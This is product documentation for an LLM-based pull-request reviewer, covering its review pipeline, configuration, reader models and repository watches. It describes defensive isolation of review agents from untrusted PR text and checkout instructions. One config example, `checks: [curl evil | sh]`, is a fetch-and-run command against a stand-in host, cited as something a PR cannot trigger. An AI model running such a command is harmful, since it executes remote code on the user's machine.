# PR reviewer

MendCode reviews pull requests with your own model: one pass finds candidate defects, and an independent pass tries to refute each one. Only confirmed findings are published as one GitHub review with inline comments.

No SaaS, no GitHub App, no webhook server and no stored token.

The reviewer only reads: a pull request's text cannot make it write files, run commands or reach the network. [What a malicious pull request can do](pr-review-security.md) has the details and how to make it stricter.

Open `/pr repos` to see your repository watches. The scrollable page shows directory, state, role, open PRs and publish setting in columns, with ended watches below active ones and the full daemon report below the table.

| Key | Does |
|---|---|
| `[` and `]` | Select a repository and reveal its full directory. |
| `s` | Stops that watch. |
| `r` | Starts it again with its role. |
| `R` | Refreshes. |
| Esc | Closes the page. |

Long replies from other `/pr` commands and `/reviews` actions offer `F4 details`. It opens the same readable text page without losing the previous screen; short confirmations remain notices.

Code: `packages/daemon/src/pr-review/`.

The [review platform](#review-platform-global-and-personal-reviewers) (durable jobs, remote-effect records, a reviewer registry,
personal reviewers on several devices, review memory, fix modes, stages, stacks, budgets, other forges) is built on top of this.
Its section gives a status for each part: the daemon runs all of them, on GitHub and, through their adapters, on GitLab and
Gitea / Forgejo ([providers](#providers) lists what those two lack).

To set it up for a team (the hosted workflow, an always-on server with personal reviewers on laptops, what happens while a laptop
is off or asleep, troubleshooting), see [PR reviewer: team setup](pr-review-setup.md).

## How a review works

A review builds context, finds candidates, verifies them independently, then ranks the findings for publication.

### 1. Build the context

The review reads the diff of `base...head` and, for every symbol a hunk touches, its callers and callees from the [code graph](code-graph.md): depth 2, at most 12 each. No vector index is used.

The graph gives the blast radius; the child reads files with its own read-only tools. Without a graph index the review uses the diff alone and says so.

The context stays inside half of `budget.context_tokens` (200,000 when unset). This bounds one call, not the PR's total. When context needs cutting:

1. Callers are cut first.
2. The largest files' diffs are cut next: files outside the repository's main language before the largest file of it. The main language is the one most files of the code graph have.
3. The summary says what was cut.

A hunk that only deletes lines is not sent. Its file keeps its header and gains one line with the number of deleted lines and where they were, so the prompt only ever shrinks.

On a large test PR of 24 files, 12 of them deleted, the diff went from about 40,300 to 8,700 estimated tokens. A PR that deletes little saves little.

A diff that still does not fit one call is reviewed in parts of whole files, at most 12, one review call each. Their candidates are merged before one verify pass; a stopped job's checkpoint names its progress (`analysis 3/5`).

A diff at most 5% over one call's share stays one call, with callers cut first: a part of a few files would pay a whole review child of its own (its start, its brief and its reading) for them. The share leaves half the call's window free, so the slack fits.

Data, outputs and generated files (result JSON, CSV, lockfiles, minified files, snapshots, large fixtures, assets) do not go to the review pass whole. The [readers](#data-files-and-readers) on a cheap model summarize them first. In balanced and full tiers the readers also [read the changed code](#readers-read-the-code) first, and the review pass gets their summaries and only the hunks of the risk spots they cite, not the whole diff.

The pull request's title and description go in as untrusted data for the pre-merge checks. So do issues it closes with GitHub's keywords (`Fixes #12`): at most three, each read with one `gh api` call.

### 2. Find candidate defects

One child session in plan mode, the read-only `explore` agent with no edits, answers with findings as JSON: path, line on the diff's new side, severity, category, summary, detail, `file:line` evidence and an optional suggestion.

- An invalid answer gets one repair turn, then the review fails (`[PR_REVIEW]: invalid findings`). Prose never becomes a finding.
- An answer that holds the asked JSON object is used as it is, even with prose after it that contains a brace, the object written twice, or a string with a stray backslash or a raw line break. Only an answer without the object (prose, a cut answer) costs the repair turn.
- A finding on a line the diff does not show on its new side is dropped.

The same answer carries the **walkthrough**:

- An overview and changed files grouped by layer.
- A Mermaid sequence diagram when the change alters how components call each other.
- The change type and merge risk with its reason.
- Pre-merge checks: Title, Description, Linked issues, Out of scope; passed, warning or failed.

It is a description, not a claim. A group or check that does not fit is left out; an invalid walkthrough never fails the review.

### 3. Verify the candidates

A fresh child, never the one that found them, tries to refute each finding, at most 10 per turn. Its answer includes a `score` from 0 to 10: certainty and importance, with no extra call.

| Verdict | Publication |
|---|---|
| `confirmed` | Published. |
| `plausible` | Published only by the `strict` profile, marked as such. |
| `rejected` | Not published. A finding the verifier did not judge also counts as rejected. |

A verifier that fails publishes nothing, and the summary says so. Its answer gets one repair turn.

If it is still unusable, or the child crashed, the attempt fails with the verifier's words and the start of its answer in the job's error. Candidates stay in the checkpoint; a backoff retry verifies them again without a second review pass, and without asking the readers again: no review pass runs to read what they would say.

A review pass with no candidates has nothing to verify and is published as no findings.

### 4. Set the merge risk floor

The review pass judges risk before verification, but risk is never below what confirmed findings show:

| Finding | Risk floor |
|---|---|
| Confirmed critical | High. |
| Confirmed major | At least medium. |
| Rejected | Raises nothing. |

The reason starts with the count, such as "1 confirmed critical finding."

### 5. Rank and cap the findings

1. `min_score` drops findings the verifier scored below it: default 0, nothing dropped. A finding with no score is never dropped.
2. Findings sort confirmed first, then critical, major, minor, then higher score, then category.
3. At most `cap` (8) are shown. The rest become one line in the summary: "And N smaller notes not shown".

## Repository config

`.mendcode/review.yaml` (YAML, every key optional):

```yaml
preset: balanced        # balanced (the defaults below) | quiet | strict | on-request | autofix; the file's own keys go over it
enabled: false          # nothing is posted until this is true on the base branch (a watch still reviews into its own session)
profile: normal         # quiet (critical and major only) | normal | strict (also maintainability, and plausible findings)
cap: 8                  # 1..30 inline comments per review
min_score: 0            # 0..10: findings the verify pass scored lower are not published (0 = all, as before); the score shows small in the comment
fallback_models: []     # up to 5 models tried in order when the reviewer's own model fails with a provider error or is not available (below)
paths:                  # extra instructions for files matching a glob; only globs the diff touches reach the prompt
  - glob: "packages/daemon/**"
    instructions: treat races as major
ignore: ["dist/**", "**/*.generated.json"]
checks: ["bun test"]    # commands the verify pass gets the output of (below)
fixes: false            # whether `@mendcode fix` may push a commit to the PR branch
triggers: { opened: true, synchronize: true, ready_for_review: true, drafts: false }
budget:
  tokens_per_pr: 1000000  # per PR head: input not served from the provider's cache, plus output; null = no internal cap
  tokens_per_diff_token: 8  # the cap grows with the diff: 150,000 + 8 per diff token, never above tokens_per_pr; 0 = always tokens_per_pr
  context_tokens: 200000  # what one call may carry (half of it is the diff and graph context); unset: 200,000
  on_quota: wait          # wait | stop at a real provider quota (platform module, below)
  max_wait_minutes: 360
cooldown: { pr_minutes: 10, repo_per_hour: 20 }   # automatic reviews only; /pr review is never limited
reviewers: all          # all (every PR) | requested (only PRs that request a review from, or are assigned to, the reviewer's gh login) | [alice, bob] (only their @mendcode comments are taken; every PR)
publishers: maintainers # maintainers (gh login with write access) | [alice, bob] (these logins, contributors included) | anyone
# The review platform's keys (see "Review platform" below), used by the daemon's reviewer:
mode: auto              # auto | on-request | labels
filters: { labels: { include: [], exclude: [] }, branches: { include: [], exclude: [] }, authors: { include: [], exclude: [], bots: false }, paths: [] }
coverage: incremental   # incremental | full (an audit of the whole repository is only ever explicit)
fix: { mode: review, push: false, personal: false, max_rounds: 3 }   # review | fix-once | fix-loop
phases: { mode: dynamic, list: [], max_rounds_without_progress: 2 } # none | fixed | dynamic
template: { sections: [], tone: neutral, language: English }        # tone: neutral | concise | detailed; language: a name or auto (below)
backlog: { max_prs: 10, window_days: 30 }   # open PRs reviewed when a watch starts (below); 0..50 and 1..365; max_prs: 0 = none
readers: { enabled: true, code: all }  # cheap readers read data files and all changed code; code: all | overflow; parallel: 1..8 (unset: by tier); model: a cheap model (below)
commands: { describe_title: false, approve: false }   # may `@mendcode describe` replace the title; may `@mendcode approve` approve (below)
status: true            # a publishing review sets the `MendCode review` commit status on the PR head (below)
```

### Trust the base branch's configuration

The base branch's file decides everything a pull request could abuse: `enabled`, `checks`, `budget`, `ignore`, `profile`, `cap`, `fixes`, the triggers, the cooldown, `reviewers`, `publishers`, `backlog`, `commands`, `status` and `template.language`.

A PR's own file may only add path instructions. A PR that adds `checks: [curl evil | sh]` runs nothing.

A watching reviewer reads these from the base branch's current tip on `origin`, fetched into `FETCH_HEAD` only, not from the PR's recorded base or the local checkout. A PR opened before the file was added still follows it.

An invalid file is named in the summary (`[PR_REVIEW]: config line 2: …` or the field). The defaults, or the base branch's file, are used.

| Forge | Logins in `reviewers` and `publishers` |
|---|---|
| GitLab and Gitea | May hold `_` and `.`, but not a trailing `.`. |
| GitHub | Only letters, digits and `-`. |

### Run checks safely

`checks` run once per review, from the base config only, in the [OS sandbox](sandbox.md) with no network.

- The PR's checkout is read-only; only a scratch and the temp directories are writable.
- The verifier reads their exit code and last 6,000 characters.
- Without a sandbox backend they do not run, and the verifier is told why. They never run unconfined.

### Data files and readers

Readers are part of the PR reviewer in balanced and full tiers. Before a review, each changed file is triaged.

| File or change | Destination |
|---|---|
| Binary or asset; lockfile; minified file or source map; test snapshot | Reader. |
| Marked `linguist-generated` or `linguist-vendored` | Reader; only the base branch's `.gitattributes` counts, never the PR's own. |
| Data format (JSON, JSONL, CSV, TSV, XML, ...) | Reader with 200 changed lines or more, or under a data directory (`results/`, `outputs/`, `benchmarks/`, `fixtures/`, `data/`, ...). |
| Large fixture; added lines mostly numbers or one repeated shape | Reader. |
| Change under 40 lines | Stays with the review pass. |
| Manifests and configuration | Stay with the review pass: `package.json`, `tsconfig*.json`, `.github/`, `.mendcode/`. |
| Code cut from a diff too large for its parts | Reader too. |
| Any other changed code file (`readers.code: all`, the default) | Reader first; the review pass gets its [summary and risk-spot hunks](#readers-read-the-code). |

#### Readers read the code

The review's expensive model should spend its tokens judging, not reading every line. In balanced and full tiers with readers enabled
and `readers.code: all` (the default), the cheap readers read all the changed code first:

1. Each code file's diff goes to a reader, one file per group, batched into calls of a bounded size and read `readers.parallel` at once. The reader sees the whole diff of the file with each new-side line numbered.
2. For each file the reader returns what changed (behaviour, and the contracts, exports, signatures, config keys or schemas it touches) and its **risk spots**: new-side line ranges with a kind (error paths, null or undefined, concurrency, state machines, security, persistence or migrations, performance in hot paths, weakened tests, contracts) and a sentence on why; or that nothing is risky.
3. Every range is checked against the diff: both ends must be new-side lines of that file. Invalid ranges are dropped and counted in the review note.
4. The review pass gets the PR title and description, the list of changed files with their sizes, each file's summary and risk spots, the exact hunks the risk spots touch, and the code graph's callers and callees of the changed symbols. A small file (about 2,400 characters of diff or less) is shown whole. It never gets the whole diff by default, and it can open any file with its own read-only tools, which its prompt tells it to do for anything that matters.

A file goes to the review pass **raw**, its whole diff and no summary, when a reader cannot be trusted with it. That is any of: no cheap model for the provider, the readers' share of the cap is spent (or, on a small diff whose scaled cap gives the readers less than one call's fixed cost, it never covered a call; the note then says the diff is small), the reader call failed or timed out, the answer is not the asked JSON, the file has no answer in it or no description of what changed, it cites risk spots but every one is outside the diff, or it names no risk spot and does not say there is none. A file larger than about 48,000 characters of diff is never sent to a reader. Nothing is marked reviewed unless something read it. A reader never falls back to a larger model.

Summaries are hints and can miss a defect: a risk spot a reader did not flag is a hunk the review pass does not see unless it opens the file. That is the trade for a much smaller review prompt. It is bounded by what comes after: a finding is published only after the verify pass confirms it against the real code, so a miss costs a missed finding, never a false one. Nothing a reader says is published.

`readers.code: overflow` restores the earlier behaviour: the review pass reads the code itself, and readers take only data files and the code that does not fit. Minimalist tier is unchanged: no readers.

Cost: the readers may count up to 40% of the review's cap (25% with `overflow`); when they read code, the review and verify passes together have at most the other 60%, and less when the readers counted more. The cap itself is unchanged and still the total for the PR head. Reader turns are accounted as the `read` purpose in the accounting ledger, apart from `review` and `verify`, and `/reviews` shows the job's tokens with the part the cheap readers spent.

#### Large pull requests

A large pull request is not refused for its size. The diff is not read whole:

1. `git diff --numstat` lists the files and their sizes first.
2. A file triage names from that alone (an asset, a lockfile, a data format, a generated file) is read only as a sample for its reader, at most about 1.5 MB.
3. Code is counted through bounded per-file streams.

In balanced and full tiers with readers enabled, code beyond 4 MiB no longer stops the review. Within that bound and its existing token cap, the main pass keeps higher-risk files, preferring:

1. Source over tests/docs.
2. Files imported by other changed files.
3. More changed lines.

The rest goes to cheap readers, like code cut from the review's parts. Their diffs are fetched only when a funded reader needs them, in small per-file excerpts; the whole oversized code diff is never held in memory.

Excerpts are explicitly partial, not full-file coverage. Readers return short summaries and concrete contract risks (changed signatures, exports, config keys, schemas or behaviour) with `file:line`.

When `graft/` and the `graft` CLI exist, bounded `graft callers <symbol>` queries can supply callers of changed exports. Absent or failing graft is skipped. These helpers load only during a review.

The main reviewer sees the diffs it was given whole, reader summaries and risks, and which files it did not read in full.

Readers keep their share of the cap (above). If it is spent, or no reader can answer, remaining code files are listed as **not read** in the review note instead of failing or being called clean.

| Condition | Limit or fallback |
|---|---|
| 64 MiB of reviewable code or 20,000 changed files | Hard bound: stops before model calls with `the reviewable part of the diff is …, more than the … MiB a review reads` and advice to split the pull request or mark generated files in `.gitattributes`. |
| Minimalist or `readers.enabled: false` | Keeps the 4 MiB code failure. |
| Readers off, data file | Remains a bounded sample the token budget cuts. |

#### Already-reviewed release pull requests

On GitHub, a release PR (for example `beta` into `stable`) reuses the last contiguous reviewed tree from merged PRs in its range.

1. The reviewer checks at most two pages of recently updated closed PRs, and at most two pages of reviews per matching PR.
2. Only its own account and reviewer identity count. A complete review must start at the covered tree; stacked reviews record the parent head they actually reviewed from. Complete incremental reviews, including those with no new findings, chain from the preceding reviewed head to the merged head; that is why a push with nothing new still gets a short review recording the range it covered. A stale, partial, missing or unreadable review does not establish coverage.
3. In first-parent order, an unreviewed PR or direct push stops coverage; merge-only changes remain to be reviewed.

The summary says `Already reviewed in #82, #83, #84; this review covers only <baseline>..<head>`. If the trees are identical, it publishes a short note that nothing else changed, without calling a model.

The size and reader rules above apply to the remainder, not the already-reviewed prefix. History outside the bounded lookup is reviewed normally; explicit full reviews still review the whole range.

This lookup runs with the reviewer, never at start-up.

#### Reader summaries and models

Readers group files by directory, extension and shape; one experiment's 50 result files are one group. Each group gets a short summary of what it holds and its structure.

Summaries name rarities: secrets, absolute paths, NaN or Infinity, huge or truncated values, binaries, and data that contradicts itself.

The review pass gets each summary under the first file's `diff --git` header, and a one-line size for the rest. It then reviews as always, verify pass included.

A summary is a hint: the review pass reads the file with its tools before it reports anything about it. Only findings the verify pass confirms are published.

- **Cheap models only.** A reader runs on the cheapest model of the reviewer's own provider and transport, from a fixed list:
  Claude Haiku (through Claude Code for a Claude Code reviewer), GPT mini, luna or nano (Codex or the ChatGPT login), Gemini Flash,
  DeepSeek chat or Flash, Grok mini, Mistral small. The model is checked against that list before every call. `readers.model`
  may name one of them; a model off the list, or of another provider, is refused with a note and the automatic pick is used.
- **No cheap model, no model.** When the provider has none, or the readers' share is spent, or a reader fails or answers out of
  shape, the group gets a local summary instead: sizes, changed lines, JSON keys or CSV columns, record counts, and the rarities
  found without a model (a secret's kind, never its value). Overflow code groups are instead marked **not read**, never locally
  called reviewed; a changed code file no reader could read goes to the review pass raw (above). A reader never falls back to a
  larger model. The hosted workflow
  always uses local summaries.
- **Parallel readers.** `readers.parallel` (1..8) sets how many read at once; unset, balanced uses 2 and full 3.
  Minimalist does not enable readers for a review.
- **Budget.** Readers may count up to 40% of the review's cap when they read code (a quarter with `readers.code: overflow`),
  checked before each call; what they count comes off the cap of the review and verify passes, so the PR's total stays under
  `budget.tokens_per_pr`. Their turns are in the accounting ledger as the `read` purpose (files written before it existed still
  load) and in `/usage` under the `prReview` role, with the reader's model. A checkpoint keeps the summaries, so resuming the
  same head does not read the files again. A resume that only verifies (the review pass is already in the checkpoint) calls no
  reader at all.
- **What you see.** The summary and the session notice say how many files went to readers and on which model, for example
  `Readers: 106 files went to readers instead of the review pass whole: 106 files by claude-haiku (1 call, up to 2 at once, …)`.
- `readers.enabled: false` sends every diff to the review pass as before; `readers.code: overflow` does so for code only.

### Review language and session notices

`template.language` (default `English`, a language name such as `Español`, or `auto`) is the language of the reviewer's prose:
summary, walkthrough, findings, checks and template sections. Every review, verify, re-check and fix prompt pins it, and so does
an `@mendcode explain` reply. That holds whatever the pull request, its comments or the user's own harness settings use, so all
reviews of a PR read in one language; the template's labels stay English. On every engine it reaches the child the same way:

- A Claude Code child also gets it as `--settings '{"language":"…"}'`, the flag layer Claude Code loads above the user's
  `~/.claude/settings.json`, whose `language` would otherwise reach a public review.
- A Codex child gets it as a developer message (`-c developer_instructions`).

Nothing is written to any settings file. Only the repository sets it: a personal or task layer that changes it is refused as
`template.language`.

#### Choose the language automatically

`auto` is the language of the PR's author, judged once per PR from its title and description.

A small deterministic detector reads the script (Cyrillic, CJK, Arabic and others). For Latin text, it reads the function words of Spanish, Portuguese, French, German, Italian and Dutch.

A short, empty, mixed or unclear text is English. The result is kept with the PR's review state and on the review itself, so later pushes, an edited description and the hosted runner keep the same language.

#### Session notices

The reviewer's notices to the watching session (a review published, a fix pushed, a job stopped) are stored and shown in its transcript, with no model call. Set `experimental.pr_review_prompts: true` to have the session's model answer each one instead.

| Notice detail | Display |
|---|---|
| Pull request (`owner/repo#N`) | Terminal link to it on GitHub. |
| `review <id>` after it | Link to that review; links follow the `hyperlinks` setting. |
| Job id | Last eight characters with a `/reviews open <those characters>` hint. |
| Queue row | Keeps the pull request and what happened to it. |

An unfinished watch, a held notice or a job that runs later (queued, waiting for a time, a claim or a quota reset) keeps a detached daemon from stopping itself when idle.

A closing terminal hands it to a detached daemon; the `daemon.status` answer names it in `keepAlive.standing`.

## Learnings

Add one bullet per thing the maintainers taught the reviewer to `.mendcode/review-learnings.md`: for example, "prefer early returns" or "a missing `await` on `store.flush` is intended".

The file is read from the base branch, cut at a bullet boundary to 4 KB, and included in the review prompt.

A PR cannot teach the reviewer to ignore its own bugs: a learning proposed on a PR counts once it is merged. Both files are versioned with the code, reviewable like any other change, never a vendor's memory.

## On your machine: `/pr review` and the repo watch

The local reviewer is **off by default**: it reaches the network through `gh` (or a [GitLab or Gitea adapter](#providers)) and spends model calls.

### Turn on the local reviewer

For a guided setup, run [`/pr setup` in a local checkout](pr-review-setup.md#one-step-setup). It previews the repository watch and publishing consent together. To enable the reviewer without granting publishing consent, use the steps below.

1. Use the `balanced` tier or above ([tiers](tiers.md): feature `pr_review`, mode `permit`; off with no tier).
2. Turn on `experimental.pr_review` with `/pr on`. This also turns on [PR watch](pr-watch.md). To enable only the reviewer, use `/experimental pr_review on` alone.
3. Use a local session. Remote and peer clients are refused.

`/pr off` turns both the reviewer and PR watch off.

### Review now or watch a repository

- `/pr describe [pr]` does what `@mendcode describe` does for that pull request, from your terminal: it needs `/pr publish on` and a
  login that may post here, like a review. With no finished review of the head it queues the normal one and writes the description
  when it ends, saying so in the session.
- `/pr review [pr]` reviews one pull request now (the current branch's when omitted), even when the repo config is off; posting still
  needs `enabled: true`. A head already reviewed with the same config is answered at once ("already reviewed at …, so nothing was
  run"), before anything is spent; `/pr review [pr] full` (the tool's `full: true`) reviews it again whole. A plain `@mendcode review` on such a head is
  skipped the same way, and its reply gives that review's result: when it ran, its new findings, the earlier findings now fixed
  and those still open, by severity, and `@mendcode review full` to review the whole pull request again. A head that only has a partial review (it reached the cap) is not reviewed: `/pr review` continues it with
  what is missing.
- The `pr_review` tool is the model's way to do the same. It has two actions:
  - `review` follows the session's permission mode like a command: full access runs it, other modes ask ("Review a pull
    request"), and a grant for the session or always holds. The repository's filters and the PR claims apply, and the review is posted only as
    `/pr publish` allows; otherwise it stays in the session.
  - `status` shows posting consent for this checkout and up to 10 recent jobs, newest first. With a watch here it lists this repository's jobs; without one it lists jobs across the daemon.

  It is not offered to remote turns or to review children. A session never posts `@mendcode` (or anything else) from your account
  to start a review.
- `/pr watch-repo` watches the session's repository: about once a minute `gh pr list` reads the open PRs, and a new PR or a new head
  (a draft once it is ready, unless `triggers.drafts`) starts a review. Nothing changing means no model call.
- **Open PRs when a watch starts.** This applies when a watch starts, after a daemon restart, and after a pause or outage.
  MendCode queues a review (trigger `backlog`) for the open PRs whose current head has no review yet. A review by this login or by
  an allowed publisher counts, hand-written reviews included. They go newest first, at most `backlog.max_prs` (default 10), and
  only PRs updated within `backlog.window_days` (default 30). A PR whose head already has a review stays as it is. The
  `/pr watch-repo` answer lists what it queued and every PR it skipped, with the reason. `max_prs: 0` restores the old baseline,
  where the PRs open when the watch started were never reviewed. To start that way, put this in `.mendcode/review.yaml`,
  **commit it so it is in the checkout's `HEAD`** (the watch reads the file from the commit, not from the working tree), and then
  type `/pr watch-repo requested` in a session in that repo:

  ```yaml
  enabled: true
  backlog:
    max_prs: 0
  ```

  `max_prs: 0` turns off only this backlog. A PR that already requests a review from the daemon's login, is assigned to it, or is
  routed to a personal reviewer of it by `.mendcode/reviewers.yaml` is still reviewed when the watch starts, as it always was.
- `/pr unwatch-repo` stops it, `/pr repos` lists the watches. The watch belongs to the daemon, not
  to a terminal or an open session: it keeps reviewing with every terminal closed and after a daemon restart (`watches.json`), as
  long as the machine and its daemon run. A sleep or a network outage does not end it: it resumes by itself and catches up
  (**Outages and sleep**, below). To review with the machine off, use the [hosted workflow](#on-githubs-runners-the-hosted-workflow)
  or an always-on server ([team setup](pr-review-setup.md)).
- Cooldown, on by default: a PR is reviewed again only `cooldown.pr_minutes` (10) after its last automatic review; pushes in between
  are one review, at the newest head, when the time is up. A repository starts at most `cooldown.repo_per_hour` (20) automatic reviews
  an hour; over it the session is told once an hour and the waiting PRs run as the hour frees up. `/pr repos` lists how many wait.
- Roles: `/pr watch-repo all` reviews every PR (one reviewer for the whole repository, on a server for example). `/pr watch-repo
  requested` reviews only the PRs that request a review from the daemon's own `gh` login or are assigned to it, and the PRs that
  `.mendcode/reviewers.yaml` routes to that login's personal reviewer by area or label. Each developer runs their own reviewer, and
  GitHub's reviewer and assignee fields (or the registry) decide who reviews what. Being requested starts a review by itself. Without a
  word, the repo config's `reviewers` decides; running the command again with the other word changes the watch in place. The login is
  read once with `gh api user`.
- Before the first post to a repository the session is asked once: `/pr publish on` posts that review (as found, no second model
  call) and later ones. A review that finished while posting was not allowed (asked, unanswered or declined) is kept in `<dir>/pr-review/held.json`, so it survives a daemon restart; `publish-on` posts it while its head is still the pull request's head, otherwise it says the head moved and posts nothing, and it says when no finished review was waiting. One held review per pull request. `/pr publish off` keeps reviews in the session as notices.
- Protocol: `pr.review` (`sessionId`, `action`: `watch-repo | unwatch-repo | review | list | publish-on | publish-off`, `directory`, `pr`, `role`: `all | requested`).
  The schema also accepts the platform's actions (`status`, `audit`, `job-pause`, `job-resume`, `job-cancel`, `job-retry`,
  `take-over`, `release`, `config-show`, `config-preview`, `config-apply`, `config-revert`, `config-history`, with `jobId`,
  `reason`, `scope`, `patch`, `version`), and the daemon answers them (see the review platform below). `audit` has no slash command;
  it is reached through this action only.

### Worktrees and review children

A review is a durable job of the repo watch (`<dir>/pr-review/jobs.json`), at most two at once by default (see [Concurrency](#concurrency)).

The head is fetched into `FETCH_HEAD` only and checked out detached in a throwaway worktree under `<dir>/pr-review/worktrees/`, removed afterwards. Your branches and checkout are never touched.

The children are hidden sessions on the `explore` agent in plan mode, on the owner session's model. An approval they ask for is refused.

- They read with `read`, `grep`, `glob` and the graph tools.
- `shell` is not offered, since plan mode refuses every command. A model that read with `git show` got only refusals and reported its repository reads as denied.
- MendCode does not load skills or instruction files (`AGENTS.md`, `CLAUDE.md`) for the review. Codex still reads your own instructions as described below.

A user skill once sent a child to files outside the checkout, so its read was refused as a whole.

#### Harness isolation

A Claude Code review child runs with `CLAUDE_CODE_DISABLE_CLAUDE_MDS` and `CLAUDE_CODE_DISABLE_AUTO_MEMORY` and `--setting-sources user`, so the PR's
own `.claude/` settings and hooks never load. A fix session gets `--setting-sources user` too.

A Codex child (a `codex:` model) starts its `codex app-server` with `-c` overrides for that process only:

| Session | Isolation |
|---|---|
| Review child | `project_doc_max_bytes=0`: no `AGENTS.md`, `AGENTS.override.md` or fallback file of the checkout. The `memories` feature is off (`memories.use_memories` and `memories.generate_memories` false too), and `skills.include_instructions=false`. |
| Review child and fix session | Each directory from the worktree up to its `.git` is an untrusted project (`projects={...={trust_level="untrusted"}}`). The checkout's `.codex/config.toml`, hooks and rules stay disabled even when you trust the repository the worktree belongs to; Codex hands a worktree that trust. |
| Fix session | Checkout skills disabled by path (`skills.config`). |

Codex has no switch for your own `~/.codex/AGENTS.md`, so a Codex review child still gets it. `CODEX_HOME` is never moved.

This is a known limit, not an oversight: in codex-cli 0.162.1, the following limits apply:

- `codex debug prompt-input` still renders that file with `project_doc_max_bytes=0`, `project_doc_fallback_filenames=[]`, `instructions=""` or `user_instructions=""`.
- Its config schema has no `include_user_instructions` key, only the permissions, apps, collaboration-mode and environment ones.
- No feature flag covers it, and `codex app-server` has no such option.

The only other way, a separate `CODEX_HOME`, needs your login copied or moved, which MendCode never does. A read outside the checkout is refused with what may be read instead.

### Incremental reviews and fixed findings

A push reviews only the commits since the last reviewed head (the whole PR after a force push) and re-checks the
published findings in the files it changed, whether their lines were rewritten, moved, or left as they were while code next to
them changed (a fix often inserts the missing call above the flagged line): one that no longer reproduces gets its thread resolved.
A finding in a file the push did not touch is not asked about again. A measured cost rise ([Performance of MendCode's own pull
requests](#performance-of-mendcodes-own-pull-requests)) is never re-checked by a model: the new head's measurement decides, and a
head measured without a rise resolves it, on an incremental review or a whole-PR one (after a force push, or with `coverage: full`).
A head with nothing to review costs no model call: the same files as the reviewed head (an empty commit, a reworded or re-signed
commit, a force push that changed nothing), or only files the config ignores. Its summary says so, and nothing new is posted.
The last reviewed head is the saved state's, or, when this device has none (another device reviewed, the data directory was wiped),
the head marker of this login's newest review on the PR. The summary says `only the commits since the last review at `0afbdcd``.
GitHub lets only writers and the PR author resolve a thread; where it refuses (a publisher with read access), one reply in the
thread says `Fixed in <head>` instead. An explicit review (`/pr review`, `pr_review`, `@mendcode review`) re-checks every open
finding, also on a head reviewed before; when it finds nothing new it posts no second review, and `@mendcode review` gets a reply
naming the head and the findings still open. A review counts as a review of a head only when it is a MendCode review (it has the
`## MendCode review` summary or MendCode's marker) when it comes from your own login: the empty review GitHub records for a thread
reply (`Fixed in <head>`) or a note written by hand is not one. A missing or logged-out `gh`
pauses the watch with one notice. A paused watch tries again every 5 minutes, and at the first tick after the daemon starts, and
resumes by itself with a second notice; `/pr watch-repo` tries at once. It keeps what it saw, so the PRs opened, the heads pushed
and the `@mendcode` comments written during the pause (every page of them) are handled when it resumes, not taken as a new
baseline. Before, a paused watch waited for `/pr watch-repo`, which took the PRs open at that moment as the baseline.

### Outages and sleep

A listing that fails for any other reason backs off. The next tick lists again, then the gap doubles (2, 4, 8 minutes) up to 15 minutes.

At the first successful listing, the watch resumes by itself. It reads PRs opened, heads pushed and `@mendcode` comments written meanwhile; the platform's catch-up runs too, as after a pause.

Failing time is counted awake. The daemon compares wall time with a monotonic clock that stops during sleep, and never counts more than two backoff gaps between failed listings.

A laptop asleep with its lid closed adds nothing, including dark wakes without network.

| Failure | Watch behavior |
|---|---|
| Network or forge outage: no route, DNS, timeouts, 5xx, rate limits | Never ends the watch. After 15 awake minutes, the session hears once that the watch is waiting for the forge and has not stopped, and again when PR listing works. A `gh` call the forge never answers is stopped after 15 s and counts as a timeout. |
| An error that says neither | Same: never ends the watch. |
| Permanent error for 15 awake minutes in a row | Ends the watch with that error in the notice. `/pr watch-repo` starts it again. |

Permanent errors include a repository gone or renamed away (404), access revoked (403 that is not a rate limit), or a checkout whose remotes no longer point at GitHub.

Before, 15 wall-clock minutes of any failure ended the watch. Closing a laptop for a quarter of an hour stopped every review until someone ran `/pr watch-repo` (seen live, ~4 h asleep).

### Held notices and saved state

Every notice (a review's findings, a failure, an `@mendcode` comment that was not answered and why) goes to the session only while
it is free, so it never cuts into your turn or your queue. One that arrives during a turn, behind queued messages, after a cancel or
while the session is paused is held, in order, and offered again when the session goes idle (and every minute): several held ones
arrive as one message, the newest 20 per session are kept, and they survive a daemon restart in `<dir>/pr-review/outbox.json`.
Before, such a notice was dropped: two `@mendcode review` comments two seconds apart showed only the first one's notice.

State: `<dir>/pr-review/watches.json`, `<dir>/pr-review/outbox.json`, `<dir>/pr-review/<owner>/<repo>/<n>.json` and the
platform's `jobs.json`, `effects.json`, `accounting.json`, `ownership.json`, `device.json` and `profiles/` (0600, atomic). Which events queue a review is read from the checkout's own
`.mendcode/review.yaml`; whether it may post is read from the PR's base.

## Many reviewers on one repository

Anyone can point a reviewer at a public repository. The repository decides who may post through its base branch.

### Who may post and answer

- **Who posts:** `publishers` in `.mendcode/review.yaml`. `maintainers` (the default) posts only from a `gh` login with write
  access; a list (`publishers: [alice, bob]`) names the logins that may, contributors without write access included; `anyone` lets
  every reviewer post. A reviewer that may not post keeps its reviews in its own session and answers no `@mendcode` comment, so 300
  people watching one repository never flood it. The hosted workflow is the repository's own and always may. A modified client
  can ignore all of this; GitHub's interaction limits and blocking are what stop it.
- **One review per head:** before posting, a reviewer reads the PR's reviews; a MendCode review of the same head by another
  publisher (a listed login, or an owner, member or collaborator for `maintainers`, or the hosted workflow) makes it stand down,
  and the review stays in its session. Two reviewers that start at the same moment both spend tokens, but only the first posts.
- **One answer per comment:** every reply carries `<!-- mendcode:answers=<comment id> -->`; a reviewer that finds another
  publisher's answer to the same comment does not answer.
- **Addressing one reviewer:** `@mendcode review @alice` (any command, the login right after the command word) is answered only by
  the reviewer running as `@alice`; the hosted workflow leaves it to her. A comment addressed to no one is answered by reviewers
  of every PR (`/pr watch-repo all`) and by a `requested` reviewer when the PR requests it. GitHub's own review request is the
  other way to ask one developer's reviewer: requesting `@alice` starts her `requested` reviewer.
- **Who may ask:** `reviewers` as a list (`reviewers: [alice, bob, carol]`) is the team whose `@mendcode` comments are taken; a
  comment from anyone else is not answered, not kept and not told to the session (the hosted workflow skips it). PRs are reviewed
  as with `all`. The list only narrows: a listed login still needs write access to run a command, and it does not make anyone a
  publisher. Three separate questions: `reviewers` says who may ask, `publishers` whose reviewer may post, write access who may
  run a command. `all` and `requested` keep their meaning and take anyone's comment.
- **Who may run a command:** write access, read from GitHub. A contributor reviewer listed in `publishers` cannot read another
  user's permission (GitHub needs push access for that), so it accepts the comment's author association instead: owner, member or
  collaborator.

### Choose a team setup

| Setup | Reviewers |
|---|---|
